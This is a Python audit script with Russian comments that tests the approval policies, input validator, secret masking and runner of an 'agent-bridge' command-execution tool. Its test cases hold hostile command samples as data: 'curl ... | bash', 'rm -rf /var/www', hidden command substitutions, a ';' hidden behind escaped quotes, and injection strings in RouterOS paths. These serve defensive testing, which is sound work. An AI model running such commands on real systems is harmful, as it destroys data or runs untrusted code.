"""Аудит agent-bridge: прогон сценариев, таблица ожидаемое/фактическое.

Запуск:  PYTHONPATH=<stub-winpty>:<корень проекта> python run_audit.py
(на Windows winpty-заглушка не нужна.)  Результат -> results.json
Реальные секреты/токены проекта НЕ используются: все секреты фиктивные.
"""
from __future__ import annotations

import asyncio, json, os, random, sys, tempfile, threading, time, traceback
from pathlib import Path
from types import SimpleNamespace

ROOT = Path(os.environ.get("BRIDGE_ROOT", "/home/claude/ab"))
sys.path.insert(0, str(ROOT))

from server.config import load_yaml
from server.router import validate as V
from server.router.pipeline import Pipeline
from server.router.policy import PolicyEngine, _split_segments
from server.router.secrets import SecretError, SecretVault
from server.router import targets as T
from server.router.targets import ConfigError, TargetRegistry
from server.terminal import marker as M, wrapper as W, vt
from server.state.runner import ExecRunner, ExecRecord
from server.state.store import ApprovalStore
from server.state.journal import Journal

TMP = Path(tempfile.mkdtemp(prefix="audit_"))
(TMP / "logs").mkdir()
HOSTS = TMP / "hosts.yaml"
HOSTS.write_text("""targets:
  vps1: {type: ssh, host: 10.0.0.1, user: u}
  prod1: {type: ssh, host: 10.0.0.2, user: u, tags: [prod]}
  strtag: {type: ssh, host: 10.0.0.3, user: u, tags: prod}
  mt: {type: routeros, host: 10.0.0.4, user: admin, password: p_mt}
  win: {type: winrm, host: 10.0.0.5, user: adm, password: p_win}
""", encoding="utf-8")
SECRETS = TMP / "secrets.yaml"
SECRETS.write_text('secrets:\n  p_mt: "Rtr0.Pass1"\n  p_win: "Pa$$w0rd1"\n  short: "ab12"\n', encoding="utf-8")

MASKF = None
POLICIES = load_yaml(ROOT / "config" / "policies.yaml")
REG = TargetRegistry(HOSTS)
VAULT = SecretVault(SECRETS)
MASKF = getattr(VAULT, "mask_output", VAULT.mask)
PIPE = Pipeline(REG, PolicyEngine(POLICIES), VAULT)

RESULTS: list[dict] = []


def case(cid, cat, title, inp, expected, sev="-", static=False):
    """Декоратор: функция возвращает (actual, ok)."""
    def deco(fn):
        t0 = time.perf_counter()
        try:
            actual, ok = fn()
            status = "PASS" if ok else "FAIL"
        except Exception as e:  # noqa
            actual, status = f"EXC {type(e).__name__}: {str(e)[:120]}", "FAIL"
        RESULTS.append(dict(id=cid, cat=cat, title=title, input=str(inp)[:200],
                            expected=str(expected), actual=str(actual)[:300],
                            status=status, sev=sev if status == "FAIL" else "-",
                            ms=round((time.perf_counter() - t0) * 1000, 1),
                            static=static))
        return fn
    return deco


def plan(raw):
    return PIPE.plan(raw)


def act(raw):
    p = plan(raw)
    if p.issues:
        return ("ISSUE:" + ",".join(i.code for i in p.issues),)
    it = p.items[0]
    return (it.tier, it.action)


# ============================================================ A. Политики
cid = 0
def A(title, raw, expected_desc, check, sev="High"):
    global cid
    cid += 1
    @case(f"A{cid:02d}", "policy", title, raw, expected_desc, sev)
    def _():
        r = act(raw)
        return r, check(r)

NOT_AUTO = lambda r: r[-1] != "auto" and not r[0].startswith("ISSUE")
IS_AUTO = lambda r: len(r) == 2 and r[1] == "auto"

# --- обходы: должны требовать подтверждения
A("scriptblock в ForEach-Object удаляет файл", r"@local Get-Date | ForEach-Object { Remove-Item C:\data\important.txt }", "не auto", NOT_AUTO, "Critical")
A("ForEach-Object + Invoke-RestMethod на localhost", r"@local Get-Date | ForEach-Object { Invoke-RestMethod -Uri http://127.0.0.1:8765/api/state }", "не auto", NOT_AUTO, "Critical")
A("Where-Object scriptblock с Stop-Process", r"@local Get-Process | Where-Object { Stop-Process -Id $_.Id }", "не auto", NOT_AUTO, "Critical")
A("подстановка $(...) внутри ls", "@vps1 ls $(rm /home/u/important.txt)", "не auto", NOT_AUTO, "Critical")
A("подстановка $(...) внутри echo", "@vps1 echo $(touch /tmp/x)", "не auto", NOT_AUTO, "Critical")
A("backtick-подстановка", "@vps1 echo `touch /tmp/x`", "не auto", NOT_AUTO, "Critical")
A("PowerShell subexpression в Get-Item", r"@local Get-Item (Remove-Item C:\x\a.txt)", "не auto", NOT_AUTO, "Critical")
A("экранированная кавычка прячет ;", r"""@vps1 echo \" ; touch /tmp/pwned""", "не auto", NOT_AUTO, "Critical")
A("экранированный апостроф прячет ;", r"@vps1 echo it\'s ; touch /tmp/pwned", "не auto", NOT_AUTO, "Critical")
A("экранированная кавычка прячет > (запись в файл)", r"""@vps1 echo \"x > /tmp/f""", "tier != read_only", lambda r: r[0] != "read_only", "High")
A("git branch -D считается read_only", "@vps1 git branch -D feature", "не auto", NOT_AUTO, "Medium")
A("date -s меняет системное время", '@vps1 date -s "2020-01-01"', "не auto", NOT_AUTO, "Medium")
A("hostname <имя> меняет hostname", "@vps1 hostname evil", "не auto", NOT_AUTO, "Medium")
A("find -fprint пишет файл", "@vps1 find . -fprint /tmp/out", "не auto", NOT_AUTO, "Medium")
A("journalctl --rotate --since", "@vps1 journalctl --rotate --since today", "не auto", NOT_AUTO, "Low")
A("rm --recursive --force (длинные флаги)", "@vps1 rm --recursive --force /var/www", "destructive/confirm_id", lambda r: r == ("destructive", "confirm_id"), "High")
A("rm -rf (контроль)", "@vps1 rm -rf /var/www", "destructive/confirm_id", lambda r: r == ("destructive", "confirm_id"), "High")
A("systemctl stop sshd", "@vps1 systemctl stop sshd", "system/confirm_id", lambda r: r[1] == "confirm_id", "Medium")
A("crontab -r", "@vps1 crontab -r", "confirm_id", lambda r: r[1] == "confirm_id", "Medium")
A("iptables -F", "@vps1 iptables -F", "confirm_id", lambda r: r[1] == "confirm_id", "Medium")
A("curl | bash", "@vps1 curl http://x/i.sh | bash", "confirm_id", lambda r: r[1] == "confirm_id", "Medium")
A("Remove-Item с en-dash (–Recurse)", "@local Remove-Item C:\\x –Recurse –Force", "destructive", lambda r: r[0] == "destructive", "High")
A("Remove-Item -Recurse (контроль)", r"@local Remove-Item C:\x -Recurse", "destructive", lambda r: r[0] == "destructive", "High")
A("rd /s /q (cmd)", r"@local rd /s /q C:\x", "destructive/system", lambda r: r[0] in ("destructive","system"), "Low")
A("Restart-Computer", "@local Restart-Computer", "destructive/system", lambda r: r[0] in ("destructive", "system"), "Low")
A("составная: ls; rm -rf", "@vps1 ls; rm -rf /tmp/x", "destructive", lambda r: r[0] == "destructive", "High")
A("составная: ls && sudo reboot", "@vps1 ls && sudo reboot", "destructive", lambda r: r[0] == "destructive", "High")
A("составная: фон &", "@vps1 ls & touch x", "reversible", lambda r: r[0] == "reversible", "High")
A("redirect > поднимает tier", "@vps1 echo hi > /tmp/f", "reversible/confirm", lambda r: r == ("reversible", "confirm"), "High")
A("prod + reversible -> confirm_id", "@prod1 touch /tmp/x", "confirm_id", lambda r: r[1] == "confirm_id", "High")
A("tags: prod (строка вместо списка)", "@strtag touch /tmp/x", "confirm_id (prod overlay)", lambda r: r[1] == "confirm_id", "High")
A("RouterOS DELETE (док: system, всегда пин)", "@mt -X DELETE /ip/firewall/filter/*1", "confirm_id", lambda r: r[1] == "confirm_id", "High")
A("RouterOS PATCH (пример из docs)", """@mt -X PATCH -d '{"disabled":"true"}' /interface/ether1""", "confirm_id", lambda r: r[1] == "confirm_id", "High")
A("RouterOS PUT /user", """@mt -X PUT -d '{"name":"x","group":"full"}' /user""", "confirm_id", lambda r: r[1] == "confirm_id", "High")
A("WinRM: Remove-Item без -Recurse", r"@win Remove-Item C:\x\a.txt", "confirm_id", lambda r: r[1] == "confirm_id", "Medium")
# --- ложные срабатывания (юзабилити): должны быть auto
A("FP: Format-Table считается destructive", "@local Get-Process | Format-Table", "read_only/auto", IS_AUTO, "Low")
A("FP: Format-List", r"@local Get-ChildItem | Format-List", "read_only/auto", IS_AUTO, "Low")
A("FP: echo kill", "@vps1 echo kill", "read_only/auto", IS_AUTO, "Low")
A("FP: Get-Content kill.txt", "@local Get-Content kill.txt", "read_only/auto", IS_AUTO, "Low")
A("FP: grep -r (нет в whitelist)", "@vps1 grep -r foo /etc", "read_only/auto", IS_AUTO, "Low")
A("FP: ls ~/.ssh (raw_remote regex)", "@local ls ~/.ssh", "auto", IS_AUTO, "Low")
A("ls (контроль)", "@vps1 ls", "read_only/auto", IS_AUTO, "Low")
A("2>&1 не режется", "@vps1 echo hi 2>&1", "read_only/auto", IS_AUTO, "Low")
A("регистр: LS", "@vps1 LS", "read_only/auto", IS_AUTO, "Low")
A("кириллица в echo", "@vps1 echo привет", "read_only/auto", IS_AUTO, "Low")
A("пустая команда @local", "@local", "ISSUE (пустая)", lambda r: r[0].startswith("ISSUE"), "Low")
A("пустая команда @vps1", "@vps1", "ISSUE (пустая)", lambda r: r[0].startswith("ISSUE"), "Low")
A("селектор в верхнем регистре (@VPS1 = @vps1)", "@VPS1 ls", "read_only/auto как у @vps1", lambda r: r == ("read_only", "auto"), "Low")
A("неизвестная цель", "@nope ls", "ISSUE unknown_target", lambda r: r[0].startswith("ISSUE"), "Low")

# ============================================================ B. Валидатор
def Bv(title, cmd, expected_codes, sev="Medium", present=True):
    global cid
    cid += 1
    @case(f"B{cid:02d}", "validate", title, cmd, ("issue " if present else "нет issue ") + str(expected_codes), sev)
    def _():
        got = {i.code for i in V.validate(cmd)}
        ok = (expected_codes in got) if present else (expected_codes not in got)
        return sorted(got), ok

Bv("exit (контроль)", "exit", "exit_forbidden")
Bv("Exit (регистр)", "Exit", "exit_forbidden")
Bv("EXIT 1", "EXIT 1", "exit_forbidden")
Bv("exit<TAB>0", "exit\t0", "exit_forbidden")
Bv("[Environment]::Exit(0)", "[Environment]::Exit(0)", "exit_forbidden")
Bv("многострочная", "ls\nrm x", "multiline", "High")
Bv("CR внутри", "ls\rrm x", "multiline", "High")
Bv("U+2028 как перевод строки", "ls\u2028rm x", "multiline", "Low")
Bv("NUL", "ls\x00", "control_chars", "High")
Bv("ESC", "ls\x1b[31m", "control_chars", "High")
Bv("tab допустим", "ls\t-la", "control_chars", "Low", present=False)
Bv("длина 4000 допустима", "a" * 4000, "too_long", "Low", present=False)
Bv("длина 4001", "a" * 4001, "too_long", "Low")
Bv("tail -f", "tail -f /var/log/x", "infinite", "Medium")
Bv("tail -fn5 (слитые флаги)", "tail -fn5 /var/log/x", "infinite", "Medium")
Bv("tail -F", "tail -F /var/log/x", "infinite", "Medium")
Bv("ping -t (Windows, бесконечный)", "ping -t 1.1.1.1", "infinite", "Medium")
Bv("Get-Content -Wait", "Get-Content C:\\x.log -Wait", "infinite", "Medium")
Bv("sudo watch", "sudo watch ls", "infinite", "Low")
Bv("top -b -n1 (не TUI) — FP", "top -b -n1", "infinite", "Low", present=False)
Bv("эмодзи ✅ как декор (docs: эмодзи отсекаются)", "ls ✅", "decorative", "Low")
Bv("стрелка → вне кавычек", "echo ok → next", "decorative", "Low")
Bv("стрелка в кавычках — данные", 'echo "→"', "decorative", "Low", present=False)

# ============================================================ C. Секреты
def C(title, fn, expected, sev="High"):
    global cid
    cid += 1
    case(f"C{cid:02d}", "secrets", title, "—", expected, sev)(fn)

C("маскирование в конце предложения (после секрета '.')", lambda: (lambda s: (s, "Pa$$w0rd1" not in s))(MASKF("The password is Pa$$w0rd1.", {"p_win"})), "секрет замаскирован")
C("секрет после '.' (a.SECRET)", lambda: (lambda s: (s, "Pa$$w0rd1" not in s))(MASKF("x.Pa$$w0rd1 y", {"p_win"})), "секрет замаскирован")
C("echo {{p}}x — суффикс прячет секрет от mask", lambda: (lambda s: (s, "Pa$$w0rd1" not in s))(MASKF("Pa$$w0rd1x", {"p_win"})), "секрет замаскирован")
C("echo x{{p}} — префикс", lambda: (lambda s: (s, "Pa$$w0rd1" not in s))(MASKF("xPa$$w0rd1", {"p_win"})), "секрет замаскирован")
C("секрет, НЕ использованный в команде (aliases=set())", lambda: (lambda s: (s, "Pa$$w0rd1" not in s))(MASKF("cfg: Pa$$w0rd1", set())), "секрет замаскирован (docs inv.4: «все»)", "Critical")
C("вывод cat secrets.yaml: нет used alias", lambda: (lambda s: (s, "Rtr0.Pass1" not in s))(MASKF("p_mt: Rtr0.Pass1", set())), "секрет замаскирован", "Critical")
C("значение с '\\n' (YAML \"abc\\n\") отклоняется", lambda: (lambda r: (r, r == "rejected"))((lambda: (SecretVault.__new__(SecretVault), None))() and (lambda p: (p.write_text('secrets:\n  a: "abc\\n"\n'), "accepted" if SecretVault(p) else "x")[1] if True else None)(TMP / "s2.yaml") if True else None) if False else _safe_secret_newline(), "SecretError")
C("неизвестный алиас -> SecretError", lambda: (lambda r: (r, r))((lambda: (VAULT.check("{{nope}}"), False)[1] if False else _raises(lambda: VAULT.check("{{nope}}"), SecretError))()), "True")
C("resolve: $ и подстановка без regex-escape", lambda: (lambda r: (r[0], r[0] == "pw=Pa$$w0rd1"))(VAULT.resolve("pw={{p_win}}")), "pw=Pa$$w0rd1")
C("повтор {{p}} дважды", lambda: (lambda r: (r[0], r[0].count("Pa$$w0rd1") == 2))(VAULT.resolve("{{p_win}} {{p_win}}")), "2 подстановки")
C("пробелы в {{ p_win }}", lambda: (lambda r: (r[0], r[0] == "Pa$$w0rd1"))(VAULT.resolve("{{ p_win }}")), "Pa$$w0rd1")
C("короткий секрет (4 симв.) маскируется только при совпадении границ", lambda: (lambda s: (s, s == "{{short}} and ab123"))(VAULT.mask("ab12 and ab123", {"short"})), "{{short}} and ab123", "Low")

def _raises(f, exc):
    try:
        f()
    except exc:
        return True
    except Exception:
        return False
    return False

def _safe_secret_newline():
    p = TMP / "s2.yaml"
    p.write_text('secrets:\n  a: "abc\\n"\n', encoding="utf-8")
    try:
        SecretVault(p)
        return ("accepted", False)
    except SecretError:
        return ("rejected", True)

# перерегистрация кривой строки выше (lambda-каша): убираем и пишем нормально
RESULTS[:] = [r for r in RESULTS if not r["title"].startswith("значение с '\\n'") and not r["title"].startswith("неизвестный алиас")]
case("C20", "secrets", "значение секрета с '\\n' (YAML) отклоняется", "a: \"abc\\n\"", "SecretError", "Low")(_safe_secret_newline)
case("C21", "secrets", "неизвестный алиас -> SecretError", "{{nope}}", "SecretError", "Low")(lambda: (lambda ok: (ok, ok))(_raises(lambda: VAULT.check("{{nope}}"), SecretError)))

# ============================================================ D. Цели
def Dt(title, spec, expect_err, sev="Medium", name="t1"):
    global cid
    cid += 1
    @case(f"D{cid:02d}", "targets", title, spec, "ConfigError" if expect_err else "OK", sev)
    def _():
        try:
            t = T._make_target(name, spec)
            return ("OK " + repr(t.tags), not expect_err)
        except ConfigError as e:
            return ("ConfigError", expect_err)
        except Exception as e:
            return (f"{type(e).__name__} (не ConfigError)", False)

cid += 1
@case(f"D{cid:02d}", "targets", "tags строкой 'prod' не должны разбиваться на символы", "tags: prod", "('prod',) или ConfigError", "High")
def _():
    try:
        t = T._make_target("t1", {"type": "ssh", "host": "h", "tags": "prod"})
    except ConfigError:
        return ("ConfigError", True)
    return (repr(t.tags), t.tags == ("prod",))
Dt("spec — строка вместо dict", "ssh", True, "Low")
Dt("порт 0", {"type": "ssh", "host": "h", "port": 0}, True, "Low")
Dt("порт 'abc'", {"type": "ssh", "host": "h", "port": "abc"}, True, "Low")
Dt("порт true", {"type": "ssh", "host": "h", "port": True}, True, "Low")
Dt("host с пробелом", {"type": "ssh", "host": "bad host"}, True, "Low")
Dt("host с \\n на конце ($ в regex)", {"type": "ssh", "host": "h\n"}, True, "Low")
Dt("user с кавычкой", {"type": "ssh", "host": "h", "user": "a'b"}, True, "Low")
Dt("identity с \\n", {"type": "ssh", "host": "h", "identity": "a\nb"}, True, "Low")
Dt("password не алиас", {"type": "winrm", "host": "h", "password": "Pa$$"}, True, "Low")
Dt("protocol у ssh", {"type": "ssh", "host": "h", "protocol": "http"}, True, "Low")

def Dr(title, cmd, expect_err, sev="High"):
    global cid
    cid += 1
    @case(f"D{cid:02d}", "routeros", title, cmd, "ConfigError" if expect_err else "OK", sev)
    def _():
        try:
            T.rewrite(REG.lookup("mt"), cmd)
            return ("OK", not expect_err)
        except ConfigError:
            return ("ConfigError", expect_err)
        except Exception as e:
            return (f"{type(e).__name__} (не ConfigError)", False)

Dr("инъекция ; в пути", "/interface; Remove-Item x", True)
Dr("инъекция $() в пути", "/interface$(whoami)", True)
Dr("backtick в пути", "/inter`face", True)
Dr("полный URL", "http://evil/x", True)
Dr("неизвестный флаг -o", "-o x /interface", True)
Dr("двойной -X", "-X GET -X POST /x", True)
Dr("тело не JSON", "-X POST -d 'not json' /x", True)
Dr("нормальный GET", "/interface", False)
Dr("глубокая вложенность JSON (3000) — без RecursionError", "-X POST -d '" + "[" * 3000 + "]" * 3000 + "' /x", False, "Medium")
Dr("огромное число в JSON (4300+ цифр)", "-X POST -d '" + "1" * 5000 + "' /x", True, "Low")

# ============================================================ E. Терминал / вывод
@case("E01", "output", "clean_output: строки с '__eap'/'__bridge_ok' не должны пропадать", "Get-Content wrapper.py", "строка сохранена", "High")
def _():
    piece = "    \"$__eap = $ErrorActionPreference; $ErrorActionPreference = 'Stop'; \"\n"
    out = M.clean_output(piece, "Get-Content wrapper.py", "a" * 16)
    return (out, len(out) == 1)

@case("E02", "output", "clean_output: head-trim `cmd in line` съедает вывод `ls`", "ls -> pools,tools,dir", "['pools','tools','dir']", "Medium")
def _():
    out = M.clean_output("pools\ntools\ndir\n", "ls", "a" * 16)
    return (out, out == ["pools", "tools", "dir"])

@case("E03", "output", "clean_output: префикс '>> ' в данных не срезается", ">> quoted text", "['>> quoted text']", "Low")
def _():
    out = M.clean_output(">> quoted text\n", "echo x", "a" * 16)
    return (out, out == [">> quoted text"])

@case("E04", "output", "strip_ansi: ESC ( B и ESC = остаются", "\\x1b(Bhello\\x1b=", "'hello'", "Low")
def _():
    s = vt.strip_ansi("\x1b(Bhello\x1b=")
    return (repr(s), s == "hello")

@case("E05", "output", "strip_ansi: SGR/OSC (контроль)", "\\x1b[31mred\\x1b[0m\\x1b]0;t\\x07", "'red'", "Low")
def _():
    s = vt.strip_ansi("\x1b[31mred\x1b[0m\x1b]0;t\x07")
    return (repr(s), s == "red")

@case("E06", "marker", "find_marker: чужой nonce игнорируется", "marker с другим nonce", "None", "High")
def _():
    r = W.find_marker("__RDY_" + "b" * 16 + "_0__\n", "a" * 16)
    return (r, r is None)

@case("E07", "marker", "find_marker: свой nonce, CRLF", "__RDY_<n>_-1__\\r\\n", "-1", "High")
def _():
    r = W.find_marker("x\r\n__RDY_" + "a" * 16 + "_-1__\r\n", "a" * 16)
    return (r, r == -1)

@case("E08", "marker", "find_marker: эхо с литералом ${rc} не срабатывает", "wrapped echo", "None", "High")
def _():
    n = "a" * 16
    r = W.find_marker(W.build_wrapped("Get-Date", n), n)
    return (r, r is None)

@case("E09", "marker", "mask_markers", "__RDY_<n>_0__", "__RDY_*_0__", "Low")
def _():
    r = W.mask_markers("x __RDY_" + "a" * 16 + "_5__ y")
    return (r, r == "x __RDY_*_0__ y")

@case("E10", "wrapper", "build_wrapped: типографский апостроф ’ ломает обёртку", "echo it’s", "в строке нет неэкранированных U+2018..U+201B", "High")
def _():
    w = W.build_wrapped("echo \"it\u2019s\"", "a" * 16)
    bad = [c for c in "\u2018\u2019\u201a\u201b" if w.count(c) % 2 == 1]
    return (f"неэкранированные: {[hex(ord(c)) for c in bad]}", not bad)

@case("E12", "wrapper", "build_wrapped: апостроф удваивается (контроль)", "echo 'x'", "''x''", "High")
def _():
    w = W.build_wrapped("echo 'x'", "a" * 16)
    return (("''x''" in w), "''x''" in w)

@case("E14", "output", "guess_prompt: '[Y/n]'", "Continue? [Y/n]", "confirm", "Low")
def _():
    g = M.guess_prompt("Continue? [Y/n]")
    return (g.kind if g else None, bool(g) and g.kind == "confirm")

@case("E15", "output", "guess_prompt: обычная строка", "done", "None", "Low")
def _():
    g = M.guess_prompt("done")
    return (g, g is None)

@case("E16", "output", "_collapse_cr: прогресс-бар \\r", "a\\rb\\rc", "c", "Low")
def _():
    r = M._collapse_cr("a\rb\rc")
    return (r, r == "c")

# --- OutputCapture / ScreenView
@case("E20", "stress", "OutputCapture: UTF-8 разрезан по байтам", "'й' по 1 байту", "й", "Medium")
def _():
    c = vt.OutputCapture()
    b = "й".encode()
    c.feed(b[:1]); c.feed(b[1:])
    return (c.since(0), c.since(0) == "й")

@case("E21", "stress", "OutputCapture: 3 МБ, память ограничена max_chars", "3M символов", "kept <= 1M", "Medium")
def _():
    c = vt.OutputCapture(max_chars=1_000_000)
    for _i in range(300):
        c.feed("x" * 10_000)
    return (f"len={len(c)}, kept={c._kept}", c._kept <= 1_010_000 and len(c) == 3_000_000)

@case("E22", "stress", "OutputCapture.since на 1 МБ: 200 вызовов (watcher+SSE)", "1 МБ x 200", "< 3 c", "Low")
def _():
    c = vt.OutputCapture(max_chars=1_000_000)
    for _i in range(100):
        c.feed("\x1b[31mline of output\x1b[0m\n" * 400)
    t = time.perf_counter()
    for _i in range(200):
        c.since(0)
    dt = time.perf_counter() - t
    return (f"{dt:.2f} c ({dt/200*1000:.1f} мс/вызов)", dt < 3)

@case("E23", "stress", "OutputCapture: 4 писателя x читатель, без исключений", "4 потока", "нет ошибок, len монотонен", "High")
def _():
    c = vt.OutputCapture(max_chars=200_000)
    errs, stop = [], False
    def w():
        try:
            for _i in range(20000):
                c.feed("data\n" * 5)
        except Exception as e:
            errs.append(e)
    def r():
        last = 0
        try:
            while not stop:
                s, end = c.since_pair(last)
                if end < last: errs.append("len regressed")
                last = end
        except Exception as e:
            errs.append(e)
    ts = [threading.Thread(target=w) for _ in range(4)]
    rt = threading.Thread(target=r); rt.start()
    [t.start() for t in ts]; [t.join() for t in ts]
    stop = True; rt.join()
    return (errs or "ok", not errs)

@case("E24", "stress", "ScreenView.feed: фаззинг 30 000 случайных VT-последовательностей (pyte)", "random ESC/CSI/OSC", "ни одного исключения (иначе reader умирает)", "High")
def _():
    import pyte
    rnd = random.Random(1337)
    pool = ["\x1b[", "\x1b]", "\x1b(", "\x1b", ";", "0", "1", "38", "48", "5", "2", "255", "999999999",
            "m", "H", "J", "K", "r", "h", "l", "?", "A", "B", "C", "D", "P", "@", "L", "M", "X", "\x07", "\r", "\n",
            "\x08", "\t", "é", "я", "\x9b", "\x90", "\x1bP", "\x1b\\", "-1", "0;0;0", " ", "q", "t", "s", "u"]
    excs = {}
    for it in range(30000):
        sv = vt.ScreenView(rnd.choice([1, 2, 40, 160]), rnd.choice([1, 2, 10, 40]))
        data = "".join(rnd.choice(pool) for _ in range(rnd.randint(1, 40)))
        try:
            sv.feed(data)
        except Exception as e:
            excs.setdefault(type(e).__name__, repr(data))
    return (excs or "0 исключений", not excs)

@case("E25", "stress", "ScreenView.resize экстремальные значения", "(1,1),(1000,300)", "без исключений", "Low")
def _():
    sv = vt.ScreenView(110, 30)
    sv.feed("hello\r\nworld\r\n")
    for c, r in ((1, 1), (1000, 300), (40, 10)):
        sv.resize(c, r)
    return ("ok", True)

# ============================================================ F. Runner (fake session)
class FakeSession:
    def __init__(self, fail_write=False):
        self.capture = vt.OutputCapture()
        self.writes = []
        self.fail_write = fail_write
        self.proc = SimpleNamespace(pid=None)
        self.alive = True
    def write(self, s):
        if self.fail_write:
            raise OSError("pty dead")
        self.writes.append(s)
    def is_alive(self): return self.alive
    def quiet_seconds(self): return 0.0

CFG = {"terminal": {"hard_timeout": 0.6, "quiet_timeout": 3.0}, "output": {"tail_lines": 40}}

@case("F01", "runner", "hard_timeout: после TIMEOUT процесс должен быть прерван (Ctrl+C)", "ping -t, hard_timeout=0.6 c", "state=TIMEOUT и \\x03 отправлен", "High")
def _():
    s = FakeSession(); r = ExecRunner(s, CFG, Journal(TMP / "logs"))
    eid = r.start("ping -t 1.1.1.1")
    time.sleep(1.2)
    st = r.records[eid].state
    sent_ctrl_c = any("\x03" in w for w in s.writes)
    return (f"state={st}, busy={r.busy()}, ctrl_c_sent={sent_ctrl_c}", st == "TIMEOUT" and sent_ctrl_c)

@case("F02", "runner", "journal.append падает в start(): runner не должен залипнуть в busy", "OSError в journal", "busy()==False", "Medium")
def _():
    class BadJournal(Journal):
        def append(self, e): raise OSError("disk full")
    s = FakeSession(); r = ExecRunner(s, CFG, BadJournal(TMP / "logs"))
    try:
        r.start("Get-Date")
    except OSError:
        pass
    time.sleep(1.8)   # hard_timeout=0.6 c: если watcher запущен — runner освободится
    return (f"busy={r.busy()} (через 1.8 c)", not r.busy())

@case("F03", "runner", "session.write падает в start(): runner не должен залипнуть", "OSError в write", "busy()==False", "Medium")
def _():
    s = FakeSession(fail_write=True); r = ExecRunner(s, CFG, Journal(TMP / "logs"))
    try:
        r.start("Get-Date")
    except OSError:
        pass
    time.sleep(0.3)
    return (f"busy={r.busy()}", not r.busy())

@case("F04", "runner", "нормальное завершение по маркеру", "Get-Date", "DONE, exit 0", "High")
def _():
    s = FakeSession(); r = ExecRunner(s, CFG, Journal(TMP / "logs"))
    eid = r.start("Get-Date"); nonce = r.records[eid].nonce
    s.capture.feed("2026-11-09\r\n__RDY_" + nonce + "_0__\r\n")
    time.sleep(0.5)
    rec = r.records[eid]
    return (f"{rec.state}, rc={rec.exit_code}, busy={r.busy()}", rec.state == "DONE" and rec.exit_code == 0 and not r.busy())

@case("F05", "runner", "ненулевой exit code", "marker rc=5", "exit_code=5", "High")
def _():
    s = FakeSession(); r = ExecRunner(s, CFG, Journal(TMP / "logs"))
    eid = r.start("x"); n = r.records[eid].nonce
    s.capture.feed("__RDY_" + n + "_5__\r\n"); time.sleep(0.5)
    return (r.records[eid].exit_code, r.records[eid].exit_code == 5)

@case("F06", "runner", "второй start() при занятом терминале", "start x2", "RuntimeError", "High")
def _():
    s = FakeSession(); r = ExecRunner(s, CFG, Journal(TMP / "logs"))
    r.start("a")
    try:
        r.start("b"); return ("no error", False)
    except RuntimeError:
        return ("RuntimeError", True)

@case("F07", "runner", "interrupt() в простое", "idle", "False", "Low")
def _():
    r = ExecRunner(FakeSession(), CFG, Journal(TMP / "logs"))
    return (r.interrupt(), r.interrupt() is False)

@case("F08", "runner", "interrupt() во время команды -> INTERRUPTED", "kill", "INTERRUPTED", "High")
def _():
    s = FakeSession(); r = ExecRunner(s, dict(CFG, terminal={"hard_timeout": 30, "quiet_timeout": 3.0}), Journal(TMP / "logs"))
    eid = r.start("sleep 100"); time.sleep(0.2)
    ok = r.interrupt(); time.sleep(0.5)
    return (f"ok={ok}, state={r.records[eid].state}", r.records[eid].state == "INTERRUPTED")

@case("F09", "runner", "records не очищается (рост памяти)", "ExecRunner.records", "есть лимит/вытеснение", "Medium", static=True)
def _():
    src = (ROOT / "server/state/runner.py").read_text(encoding="utf-8")
    has_evict = "popitem" in src or "del self.records" in src or "self.records.pop" in src
    return ("вытеснения нет" if not has_evict else "есть", has_evict)

@case("F10", "runner", "вывод с секретом маскируется в output_tail", "echo Pa$$w0rd1", "{{p_win}}", "High")
def _():
    s = FakeSession(); r = ExecRunner(s, CFG, Journal(TMP / "logs"), mask_fn=MASKF)
    eid = r.start("echo {{p}}", used_aliases={"p_win"}); n = r.records[eid].nonce
    s.capture.feed("Pa$$w0rd1\r\n__RDY_" + n + "_0__\r\n"); time.sleep(0.5)
    t = r.records[eid].output_tail or ""
    return (t, "Pa$$w0rd1" not in t)

# ============================================================ G. Runtime
from server import runtime as RT
from server.runtime import ctx

@case("G01", "runtime", "History.add: id уникален при серии вставок", "300 add подряд", "300 уникальных id", "Low")
def _():
    h = RT.History(TMP / "logs")
    for i in range(300):
        h.add({"raw": f"c{i}"})
    ids = {x["id"] for x in h._items}
    return (f"уникальных {len(ids)} из 300", len(ids) == 300)

@case("G02", "runtime", "History.finish_exec: перезапись файла 10 000 строк", "10k строк", "< 100 мс", "Low")
def _():
    d = TMP / "hist"; d.mkdir(exist_ok=True)
    h = RT.History(d)
    lines = [json.dumps({"id": f"h_{i}", "exec_id": f"cmd_{i:010x}", "raw": "x" * 100, "state": "DONE"}) for i in range(10000)]
    (d / "history.jsonl").write_text("\n".join(lines) + "\n", encoding="utf-8")
    h._items = [{"id": "h_x", "exec_id": "cmd_zz", "state": "RUNNING", "started": time.time()}]
    h._items[0]["id"] = "h_9999"; h._items[0]["exec_id"] = f"cmd_{9999:010x}"
    t = time.perf_counter()
    h.finish_exec(SimpleNamespace(id=f"cmd_{9999:010x}", state="DONE", exit_code=0, finished=time.time()))
    ms = (time.perf_counter() - t) * 1000
    return (f"{ms:.0f} мс", ms < 100)

@case("G03", "runtime", "ext_dedup: окно 90 c — дубль через границу бакета", "t=89.9 и t=90.1", "второй вызов = дубль", "Low")
def _():
    RT._ext_seen.clear()
    real = time.time
    try:
        time.time = lambda: 89.9; a = RT.ext_dedup("h1")
        time.time = lambda: 90.1; b = RT.ext_dedup("h1")
    finally:
        time.time = real
    return (f"first={a}, second={b}", a is False and b is True)

@case("G04", "runtime", "ext_dedup: LRU ограничен 400", "1000 разных hash", "<= 400", "Low")
def _():
    RT._ext_seen.clear()
    for i in range(1000):
        RT.ext_dedup(f"h{i}")
    return (len(RT._ext_seen), len(RT._ext_seen) <= 400)

@case("G05", "runtime", "EventBus: capacity 10 000 и since()", "12 000 событий", "len==10000, since(11990)=10", "Medium")
def _():
    b = RT.EventBus(10000)
    for i in range(12000):
        b.publish("x", n=i)
    return (f"{len(b._events)}, since={len(b.since(11990))}", len(b._events) == 10000 and len(b.since(11990)) == 10)

@case("G06", "stress", "EventBus.since: 1000 опросов при полном буфере (SSE)", "10k событий", "< 0.5 c", "Low")
def _():
    b = RT.EventBus(10000)
    for i in range(10000):
        b.publish("x")
    t = time.perf_counter()
    for _i in range(1000):
        b.since(9990)
    dt = time.perf_counter() - t
    return (f"{dt:.2f} c", dt < 0.5)

@case("G07", "runtime", "_JOBS_RE: перевод строки в аргументе jobs type", "jobs type <id> y\\nRemove-Item x", "не матчится (или arg без \\n)", "Critical")
def _():
    m = RT.is_jobs_command("@local jobs type cmd_0123456789 y\nRemove-Item C:\\x")
    arg = m.group("arg") if m else None
    return (repr(arg), not (arg and "\n" in arg))

